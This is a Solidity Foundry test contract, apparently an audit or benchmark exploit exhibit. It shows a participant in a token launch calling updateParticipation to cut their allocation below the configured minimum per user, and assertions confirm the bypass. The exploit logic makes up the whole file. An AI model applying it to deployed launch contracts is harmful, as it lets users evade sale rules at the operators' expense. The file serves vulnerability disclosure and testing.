// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Types.sol";

contract Exploit_259_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(user1);

        LaunchGroupSettings memory settings = _setupGroupAndPrice();
        ParticipationRequest memory prevReq = _participateUser1();
        UpdateParticipationRequest memory upd = _updateBelowMin(prevReq);

        ParticipationInfo memory info = launch.getParticipationInfo(upd.newLaunchParticipationId);
        assertLt(info.tokenAmount, settings.minTokenAmountPerUser, "min bypass failed");
        assertEq(info.tokenAmount, 100 * 10 ** launch.tokenDecimals(), "token amount mismatch");
    }

    function _setupGroupAndPrice() private returns (LaunchGroupSettings memory settings) {
        settings = _setupLaunchGroup();
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 1e6, isEnabled: true})
        );
    }

    function _participateUser1() private returns (ParticipationRequest memory request) {
        request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(request));
        vm.startPrank(user1);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(request, sig);
        vm.stopPrank();
    }

    function _updateBelowMin(ParticipationRequest memory prevReq)
        private
        returns (UpdateParticipationRequest memory request)
    {
        request = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevReq.launchParticipationId,
            newLaunchParticipationId: bytes32("newPart"),
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 100 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(request));
        vm.prank(user1);
        launch.updateParticipation(request, sig);
    }
}
